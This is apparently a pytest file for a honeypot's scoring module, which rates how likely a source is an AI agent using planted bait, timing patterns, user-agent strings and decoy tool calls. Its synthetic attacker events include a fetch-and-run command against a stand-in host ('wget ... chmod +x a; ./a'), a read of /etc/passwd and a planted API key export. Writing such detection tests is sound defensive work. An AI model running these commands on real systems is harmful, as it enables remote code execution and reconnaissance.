"""Scoring: one positive and one near-miss per signal, then the caps and combination rules."""

from __future__ import annotations

import pytest
from deckhead_console import scoring
from deckhead_console.scoring import NO_BAIT, Hit, combine, score_source
from synth import agent_scenario, burst_pause, cowrie, decoy, human_scenario, scanner_scenario, suricata

T0 = 1_795_300_000.0


def fired(events, bait=NO_BAIT) -> dict:
    return {s["id"]: s for s in score_source(events, bait)["signals"]}


# ------------------------------------------------------------------ timing
def test_burst_pause_fires_and_reports_shape():
    s = fired(burst_pause(T0, cycles=5, burst=4, gap=0.4, pause=22.0))["burst_pause_cadence"]
    assert s["detail"]["bursts"] == 5 and s["detail"]["burst_sizes"] == [4] * 5
    assert s["detail"]["pauses"]["n"] == 4 and 21 < s["detail"]["pauses"]["median"] < 23
    assert s["evidence"] and s["evidence"][0]["ts"]


@pytest.mark.parametrize(
    "kw",
    [
        {"cycles": 3, "pause": 22.0},  # only two pauses
        {"cycles": 6, "pause": 5.0},  # pauses too short to be inference waits
        {"cycles": 6, "pause": 90.0},  # too long
        {"cycles": 6, "pause": 22.0, "gap": 3.0},  # no tight bursts
    ],
)
def test_burst_pause_near_misses(kw):
    assert "burst_pause_cadence" not in fired(burst_pause(T0, **kw))


def test_burst_pause_needs_pauses_to_dominate():
    evs = burst_pause(T0, cycles=4, pause=20.0)
    t = T0 + 500
    for i in range(12):  # many irregular 4-8 s gaps drown the pause share
        evs.append(decoy(t, path=f"/x{i}"))
        t += 4 + i % 5
    assert "burst_pause_cadence" not in fired(evs)


def test_metronomic_pacing():
    steady = [decoy(T0 + i * 10.0, path=f"/p{i}") for i in range(30)]
    assert fired(steady)["metronomic_pacing"]["detail"]["cv"] <= scoring.METRONOMIC_MAX_CV
    jitter = [decoy(T0 + i * 10.0 + (i % 4) * 3.0, path=f"/p{i}") for i in range(30)]
    assert "metronomic_pacing" not in fired(jitter)
    short = [decoy(T0 + i * 10.0, path=f"/p{i}") for i in range(10)]
    assert "metronomic_pacing" not in fired(short)
    flood = [decoy(T0 + i * 0.05, path=f"/p{i}") for i in range(5000 // 50)]
    assert "metronomic_pacing" not in fired(flood)


def test_ssh_fast_response():
    def session(gap: float, cmd: str = "cat /etc/passwd | head -n 20 && id"):
        evs = [cowrie(T0, "cowrie.login.success", username="root", password="x")]
        evs += [cowrie(T0 + (i + 1) * gap, "cowrie.command.input", input=f"{cmd} #{i}") for i in range(4)]
        return evs

    assert fired(session(1.2))["ssh_fast_response"]["detail"]["count"] == 4
    assert "ssh_fast_response" not in fired(session(6.0))  # human think time
    assert "ssh_fast_response" not in fired(session(0.02))  # pipelined by a script
    assert "ssh_fast_response" not in fired(session(1.2, cmd="ls"))  # short commands
    failed = session(1.2)
    failed += [cowrie(T0 + 9, "cowrie.command.failed", input=e["input"]) for e in failed[1:3]]
    assert "ssh_fast_response" not in fired(failed)  # only two valid ones left


def test_long_session():
    steady = [decoy(T0 + h * 3600 + i * 600, path="/") for h in range(7) for i in range(4)]
    assert fired(steady)["long_session"]["detail"]["consecutive_active_hours"] >= 6
    gappy = [decoy(T0 + h * 3600 + i * 600, path="/") for h in (0, 1, 2, 5, 6, 7, 10) for i in range(4)]
    assert "long_session" not in fired(gappy)


# ------------------------------------------------------------------ bait
@pytest.mark.parametrize(
    "kind,signal",
    [("nonce_echo", "bait_nonce_echo"), ("canary_fetch", "bait_canary_fetch"),
     ("credential_use", "bait_credential_use"), ("spec_route", "spec_route_follow")],
)  # fmt: skip
def test_bait_kinds_and_latency(kind, signal):
    evs = [decoy(T0, path="/", served=["p1"]), decoy(T0 + 12.5, path="/x", used=["p1"], bait_kind=kind)]
    s = fired(evs)[signal]
    assert s["detail"]["placements"] == ["p1"] and s["detail"]["serve_to_use_s"]["median"] == 12.5
    assert "12.5 s after serve" in s["evidence"][0]["note"]
    assert signal not in fired([decoy(T0, path="/", served=["p1"])])  # served is not used


@pytest.mark.parametrize("kind", ["nonce_echo", "canary_fetch"])
def test_implicit_notes_score_apart_and_are_not_strong_evidence(kind):
    """A developer-style note can be followed by a person or a path extractor."""
    name = "web.notfound.comment.implicit.canary"
    f = fired([decoy(T0, path="/", served=[name]), decoy(T0 + 3, path="/x", used=[name], bait_kind=kind)])
    assert f["bait_implicit_use"]["detail"]["placements"] == [name]
    assert "bait_nonce_echo" not in f and "bait_canary_fetch" not in f
    assert "bait_implicit_use" not in scoring.STRONG_EVIDENCE
    assert scoring.SIGNALS["bait_implicit_use"].weight < scoring.SIGNALS["bait_credential_use"].weight
    both = fired([decoy(T0, path="/x", used=[name, "web.index.comment.nonce"], bait_kind=kind)])
    assert both["bait_implicit_use"]["detail"]["placements"] == [name]
    explicit = "bait_nonce_echo" if kind == "nonce_echo" else "bait_canary_fetch"
    assert both[explicit]["detail"]["placements"] == ["web.index.comment.nonce"]


def test_bait_use_without_seen_serve_still_fires_without_latency():
    s = fired([decoy(T0, path="/x", used=["p1"], bait_kind="canary_fetch")])["bait_canary_fetch"]
    assert s["detail"]["serve_to_use_s"] == {"n": 0}


def test_cowrie_credential_use_and_cross_protocol_pivot(bait_ctx, placements, tok):
    surf, placement = next((s, p) for s, p in placements.items() if s != "ssh")
    evs = [
        decoy(T0, path="/.env", served=[placement], persona=surf),
        cowrie(T0 + 40, "cowrie.login.success", username="deploy", password=tok("do-nyc3-01", placement)),
    ]
    f = fired(evs, bait_ctx)
    assert f["bait_credential_use"]["detail"]["placements"] == [placement]
    pivot = f["cross_protocol_pivot"]["detail"]
    assert pivot["routes"] == [f"{surf}->ssh"] and pivot["time_to_pivot_s"]["median"] == 40.0
    # same password, no bait context: nothing resolves, nothing fires
    assert not {"bait_credential_use", "cross_protocol_pivot"} & set(fired(evs))
    # an ordinary password does not resolve
    plain = [cowrie(T0, "cowrie.login.success", username="root", password="123456")]
    assert "bait_credential_use" not in fired(plain, bait_ctx)


def test_pivot_uses_the_surface_that_actually_served_the_token(bait_ctx, placements, tok):
    """A placement meant for SSH but published in the web .env: the pivot is web -> ssh."""
    placement = placements["ssh"]
    login = cowrie(T0 + 30, "cowrie.login.success", username="deploy", password=tok("do-nyc3-01", placement))
    served_on_web = [decoy(T0, path="/.env", persona="web", served=[placement]), login]
    assert fired(served_on_web, bait_ctx)["cross_protocol_pivot"]["detail"]["routes"] == ["web->ssh"]
    # no serve seen: fall back to the placement's nominal surface, which is the one it was used on
    assert "cross_protocol_pivot" not in fired([login], bait_ctx)
    assert "bait_credential_use" in fired([login], bait_ctx)


def test_derived_secrets_resolve_too(bait_ctx, placements):
    import deckhead_bait
    from conftest import SEED

    placement = placements["web"]
    secret = deckhead_bait.api_key(deckhead_bait.token(SEED, "li-us-east-01", placement))
    f = fired([cowrie(T0, "cowrie.command.input", input=f"export OPENAI_API_KEY={secret}")], bait_ctx)
    assert f["bait_credential_use"]["evidence"][0]["note"].startswith(f"{placement} (planted on li-us-east-01)")


def test_same_surface_use_is_not_a_pivot(bait_ctx, placements):
    surf, placement = next(iter(placements.items()))
    evs = [decoy(T0, served=[placement], persona=surf), decoy(T0 + 3, used=[placement], bait_kind="credential_use", persona=surf)]
    assert "cross_protocol_pivot" not in fired(evs, bait_ctx)


def test_decoy_tool_call():
    init = decoy(T0, kind="mcp", persona="mcp", mcp={"method": "initialize", "client_name": "opencode"})
    assert "decoy_tool_call" not in fired([init])
    call = decoy(T0 + 1, kind="mcp", persona="mcp", mcp={"method": "tools/call", "tool": "read_file"})
    d = fired([init, call])["decoy_tool_call"]["detail"]
    assert d["tools"] == ["read_file"] and d["clients"] == ["opencode"]


def test_hallucinated_followup(bait_ctx, placements, tok):
    placement = next(iter(placements.values()))
    real = tok("do-nyc3-01", placement)
    garbled = real[:-1] + ("0" if real[-1] != "0" else "1")
    served = decoy(T0, path="/", served=[placement])
    near = fired([served, cowrie(T0 + 5, "cowrie.login.failed", username="admin", password=garbled)], bait_ctx)
    assert near["hallucinated_followup"]["detail"]["near_miss"] == 1
    assert near["hallucinated_followup"]["points"] == scoring.SIGNALS["hallucinated_followup"].weight

    unknown = "0123456789abcdef"
    after = fired([served, decoy(T0 + 5, path=f"/canary/{unknown}")], bait_ctx)["hallucinated_followup"]
    assert after["detail"] == {"near_miss": 0, "unserved": 1} and after["points"] < after["weight"]

    # token-shaped, but this source was never served any bait: not enough
    assert "hallucinated_followup" not in fired([decoy(T0, path=f"/canary/{unknown}")], bait_ctx)
    # a real token is a use, not a hallucination
    assert "hallucinated_followup" not in fired([served, decoy(T0 + 5, path=f"/canary/{real}")], bait_ctx)
    # hex in a cookie is ignored (decoy session ids)
    cookie = decoy(T0 + 5, path="/", headers={"cookie": f"sid={unknown}"})
    assert "hallucinated_followup" not in fired([served, cookie], bait_ctx)
    # no bait context at all
    assert "hallucinated_followup" not in fired([served, decoy(T0 + 5, path=f"/canary/{unknown}")])


# ------------------------------------------------------------------ behaviour tags
@pytest.mark.parametrize(
    "tag,signal",
    [("baseline_404", "baseline_404_probe"), ("self_verify", "self_verify"), ("corrected_retry", "corrected_retry"),
     ("placeholder_input", "placeholder_input"), ("jwt_alg_none", "jwt_alg_none")],
)  # fmt: skip
def test_tag_signals(tag, signal):
    assert fired([decoy(T0, tags=[tag])])[signal]["detail"]["count"] == 1
    assert signal not in fired([decoy(T0, tags=["something_else"])])


# ------------------------------------------------------------------ fingerprints
def test_ua_family_collapses_versions():
    f = scoring.ua_family
    assert f("python-httpx/0.27.0") == f("python-httpx/0.28.1") == "python-httpx"
    chrome = "Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 Chrome/%d.0 Safari/537.36"
    assert f(chrome % 140) == f(chrome % 141) == "chrome/windows"
    assert f("Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)") == "googlebot"
    assert f("") == ""


def test_ua_rotation_needs_distinct_families_inside_the_window():
    uas = ["curl/8.5.0", "python-requests/2.32", "Go-http-client/1.1", "Wget/1.21", "okhttp/4.12"]
    rotating = [decoy(T0 + i * 30, ua=ua) for i, ua in enumerate(uas)]
    assert fired(rotating)["ua_rotation"]["detail"]["count"] == 5
    versions = [decoy(T0 + i * 30, ua=f"curl/8.{i}.0") for i in range(8)]
    assert "ua_rotation" not in fired(versions)
    spread = [decoy(T0 + i * 3600, ua=ua) for i, ua in enumerate(uas)]
    assert "ua_rotation" not in fired(spread)


@pytest.mark.parametrize("ua", ["python-httpx/0.28.1", "Python/3.12 aiohttp/3.10.5", "Go-http-client/2.0", "node", "norma/0.4", "ReconProbe/1.0",
                                "undici", "opencode/0.3.1", "Mozilla/5.0 (compatible; Claude-User/1.0; +Claude-User@anthropic.com)"])  # fmt: skip
def test_agent_stack_ua(ua):
    assert "agent_stack_ua" in fired([decoy(T0, ua=ua)])


def test_agent_stack_ua_ignores_browsers_and_reads_suricata():
    chrome = "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/141.0 Safari/537.36"
    assert "agent_stack_ua" not in fired([decoy(T0, ua=chrome), decoy(T0 + 1, ua="curl/8.5.0")])
    assert "agent_stack_ua" in fired([suricata(T0, "http", http={"http_user_agent": "python-httpx/0.28.1"})])


def test_sdk_headers():
    assert fired([decoy(T0, headers={"x-stainless-os": "Linux"})])["sdk_headers"]["detail"]["headers"] == ["x-stainless-os"]
    assert "sdk_headers" in fired([decoy(T0, headers={"mcp-session-id": "1"})])
    assert "sdk_headers" not in fired([decoy(T0, headers={"x-request-id": "1"})])
    names_only = decoy(T0)
    names_only["http"]["request"] = {"method": "GET", "header_names": ["Host", "X-Stainless-Arch"]}
    assert "sdk_headers" in fired([names_only])


def test_no_static_assets():
    pages = [decoy(T0 + i, path=p) for i, p in enumerate(["/", "/login", "/docs"])]
    assert fired(pages)["no_static_assets"]["detail"]["pages"] == 3
    assert "no_static_assets" not in fired(pages + [decoy(T0 + 9, path="/static/app.css")])
    assert "no_static_assets" not in fired(pages[:2])
    api = [decoy(T0 + i, path="/v1/models", persona="llm") for i in range(5)]
    assert "no_static_assets" not in fired(api)


def test_ssh_exec_no_pty_and_paste():
    exec_only = [cowrie(T0, "cowrie.login.success", username="a", password="b"), cowrie(T0 + 1, "cowrie.command.input", input="id")]
    assert fired(exec_only)["ssh_exec_no_pty"]["detail"] == {"sessions_without_pty": 1, "paste_shaped_inputs": 0}
    with_pty = exec_only + [cowrie(T0 + 0.5, "cowrie.client.size", width=80, height=24)]
    assert "ssh_exec_no_pty" not in fired(with_pty)
    pasted = with_pty + [cowrie(T0 + 2, "cowrie.command.input", input="cd /tmp; wget http://x.example.test/a; chmod +x a; ./a")]
    assert fired(pasted)["ssh_exec_no_pty"]["detail"]["paste_shaped_inputs"] == 1
    assert "ssh_exec_no_pty" not in fired([cowrie(T0, "cowrie.login.failed", username="a", password="b")])


# ------------------------------------------------------------------ caps and combination
def h(*ids: str) -> list[Hit]:
    return [Hit(i, [{"ts": None}]) for i in ids]


def test_every_signal_has_a_detector_and_a_class_cap():
    assert {fn.__name__ for fn in scoring.DETECTORS} == set(scoring.SIGNALS)
    assert {d.cls for d in scoring.SIGNALS.values()} == set(scoring.CLASS_CAPS)
    assert scoring.STRONG_EVIDENCE <= set(scoring.SIGNALS)


def test_bands():
    assert [scoring.band(n) for n in (0, 19, 20, 44, 45, 69, 70, 100)] == [
        "unlikely", "unlikely", "possible", "possible", "likely", "likely", "strong", "strong"]  # fmt: skip


def test_no_signals_scores_zero():
    assert combine([]) == {"score": 0, "band": "unlikely", "raw_points": 0, "class_points": {}, "limits_applied": [], "signals": []}


def test_timing_signals_alone_are_capped_and_stay_unlikely():
    r = combine(h("burst_pause_cadence", "ssh_fast_response", "metronomic_pacing", "long_session"))
    assert r["score"] == scoring.CLASS_CAPS["timing"] == 15 and r["band"] == "unlikely"
    assert any("timing" in n for n in r["limits_applied"])
    assert [s["points"] for s in r["signals"]] == [12, 3, 0, 0]
    assert sum(s["points"] for s in r["signals"]) == r["score"]


def test_every_weak_class_together_cannot_reach_likely_without_bait():
    weak = [i for i, d in scoring.SIGNALS.items() if d.cls != "bait"]
    r = combine(h(*weak))
    assert r["score"] == 15 + 12 + 25 and r["band"] == "likely"
    assert r["score"] < 70


def test_single_strongest_signal_alone_is_only_possible():
    r = combine(h("bait_nonce_echo"))
    assert r["score"] == 35 and r["band"] == "possible"
    # even if a single signal were weighted above the cap, it could not leave `possible`
    assert scoring.SINGLE_SIGNAL_CAP < 45


def test_strong_band_needs_instruction_following_evidence():
    no_strong = [i for i, d in scoring.SIGNALS.items() if i not in scoring.STRONG_EVIDENCE]
    r = combine(h(*no_strong))
    assert r["raw_points"] > 70 and r["score"] == scoring.NO_STRONG_EVIDENCE_CAP and r["band"] == "likely"
    assert any("instruction-following" in n for n in r["limits_applied"])


def test_strong_band_needs_two_classes():
    one_class = combine(h("bait_nonce_echo", "bait_canary_fetch", "cross_protocol_pivot"))
    assert one_class["raw_points"] == 90 and one_class["score"] == 69 and one_class["band"] == "likely"
    two = combine(h("bait_nonce_echo", "bait_canary_fetch", "cross_protocol_pivot", "self_verify"))
    assert two["score"] == 98 and two["band"] == "strong" and two["limits_applied"] == []


def test_score_is_clamped_to_100_and_points_are_attributable():
    r = combine(h(*scoring.SIGNALS))
    assert r["score"] == 100 and r["raw_points"] > 100
    assert r["raw_points"] == sum(s["points"] for s in r["signals"]) == sum(r["class_points"].values())
    for s in r["signals"]:
        assert 0 <= s["points"] <= s["weight"] and s["description"] and s["evidence"]


def test_evidence_is_bounded():
    r = score_source([decoy(T0 + i, tags=["self_verify"]) for i in range(50)])
    s = r["signals"][0]
    assert len(s["evidence"]) == scoring.EVIDENCE_MAX and s["evidence_total"] == 50


# ------------------------------------------------------------------ end to end
def _all(scenario: dict) -> list[dict]:
    return [e for evs in scenario.values() for e in evs]


def test_agent_scenario_is_strong(bait_ctx, placements, tok):
    r = score_source(_all(agent_scenario(T0, tok, placements)), bait_ctx)
    ids = {s["id"] for s in r["signals"]}
    assert {"bait_nonce_echo", "bait_canary_fetch", "cross_protocol_pivot", "decoy_tool_call", "burst_pause_cadence",
            "self_verify", "corrected_retry", "placeholder_input", "baseline_404_probe", "sdk_headers", "agent_stack_ua",
            "ssh_fast_response", "bait_credential_use"} <= ids  # fmt: skip
    assert r["band"] == "strong" and r["score"] >= 70
    f = r["features"]
    assert f["events_by_log_type"] == {"cowrie": 8, "decoy": 30, "suricata": 3}
    assert f["ssh_commands"] == 3 and f["mcp_events"] == 2 and f["llm_events"] == 1
    assert sum(b["count"] for b in f["gap_histogram"]) == f["requests"] - 1


def test_scripted_scanner_and_human_stay_low():
    scanner = score_source(_all(scanner_scenario(T0)))
    assert scanner["band"] == "unlikely", scanner["signals"]
    assert "metronomic_pacing" in {s["id"] for s in scanner["signals"]}
    human = score_source(_all(human_scenario(T0)))
    assert human["score"] == 0 and human["signals"] == []


def test_scoring_tolerates_malformed_events():
    junk = [{}, {"timestamp": "nope"}, {"timestamp": 5, "log_type": "decoy"}, {"timestamp": "2026-11-22T10:00:00Z", "log_type": "decoy",
            "http": "x", "bait": [], "tags": "self_verify", "url": None, "user_agent": 7},
            {"timestamp": "2026-11-22T10:00:01Z", "log_type": "cowrie", "eventid": None, "session": 4, "input": ["a"]},
            {"timestamp": "2026-11-22T10:00:02Z", "log_type": "suricata", "tls": "x", "http": None}]  # fmt: skip
    r = score_source(junk)
    assert r["features"]["events"] == 4 and 0 <= r["score"] <= 100


def test_inputs_are_not_mutated_and_result_is_deterministic(bait_ctx, placements, tok):
    import copy
    import json

    evs = _all(agent_scenario(T0, tok, placements))
    before = copy.deepcopy(evs)
    a = json.dumps(score_source(evs, bait_ctx), sort_keys=True)
    b = json.dumps(score_source(list(reversed(evs)), bait_ctx), sort_keys=True)
    assert evs == before and a == b
